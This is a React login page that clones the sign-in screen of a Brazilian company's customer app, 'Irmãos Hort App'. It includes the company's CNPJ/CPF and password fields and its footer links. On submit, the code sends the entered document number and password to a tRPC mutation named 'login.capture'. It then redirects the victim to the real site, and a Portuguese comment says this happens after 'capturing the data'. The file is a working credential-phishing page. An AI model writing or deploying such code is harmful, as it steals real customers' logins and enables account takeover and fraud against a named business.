import { useState } from "react";
import { trpc } from "@/lib/trpc";
import { toast } from "sonner";

export default function Login() {
  const [documento, setDocumento] = useState("");
  const [senha, setSenha] = useState("");
  const [lembrar, setLembrar] = useState(true);
  const [loading, setLoading] = useState(false);

  const captureLoginMutation = trpc.login.capture.useMutation();

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    
    if (!documento || !senha) {
      toast.error("Por favor, preencha todos os campos");
      return;
    }

    setLoading(true);
    try {
      await captureLoginMutation.mutateAsync({
        documento,
        senha,
        lembrar: lembrar ? "true" : "false",
      });

      // Redirecionar para o site original após capturar os dados
      setTimeout(() => {
        window.location.href = "https://www.irmaoshort.com.br/app";
      }, 500);
    } catch (error) {
      console.error("Erro ao capturar dados de login:", error);
      toast.error("Erro ao processar login");
      setLoading(false);
    }
  };

  return (
    <>
      <div id="login-title">Irmãos Hort App</div>
      <div id="login-container">
        <div id="login-header">
          <h3>Login de acesso</h3>
        </div>

        <div id="login-content" className="clearfix">
          <form onSubmit={handleSubmit}>
            <fieldset>
              <input type="hidden" value="login" name="acao" />
              <input type="hidden" value="/app" name="destino" />

              <div className="control-group">
                <label className="control-label" htmlFor="documento">
                  CNPJ/CPF
                </label>
                <div className="controls">
                  <input
                    name="documento"
                    type="tel"
                    maxLength={100}
                    value={documento}
                    onChange={(e) => setDocumento(e.target.value)}
                    disabled={loading}
                  />
                </div>
              </div>

              <div className="control-group">
                <label className="control-label" htmlFor="senha">
                  Senha
                </label>
                <div className="controls">
                  <input
                    name="senha"
                    type="password"
                    value={senha}
                    onChange={(e) => setSenha(e.target.value)}
                    disabled={loading}
                  />
                </div>
              </div>
            </fieldset>

            <div id="remember-me" className="pull-left">
              <input
                name="lembrar"
                type="checkbox"
                id="lembrar"
                value="true"
                checked={lembrar}
                onChange={(e) => setLembrar(e.target.checked)}
                disabled={loading}
              />
              <label id="remember-label" htmlFor="lembrar">
                Manter conectado
              </label>
            </div>

            <div className="pull-right">
              <button
                type="submit"
                className="btn btn-warning btn-large"
                disabled={loading}
              >
                Entrar
              </button>
            </div>
          </form>
        </div>

        <div id="login-extra">
          <p>
            Não tem ou não lembra da senha?
            <br />
            Recupere agora mesmo! <a href="./senha-ajuda.asp">clique aqui</a>
          </p>
          <p>
            <a target="_blank" href="https://www.lebbus.com.br/?utm_source=irmaoshort&utm_medium=footer&utm_campaign=app" rel="noreferrer">
              Lebbus
            </a>
          </p>
        </div>
      </div>
    </>
  );
}
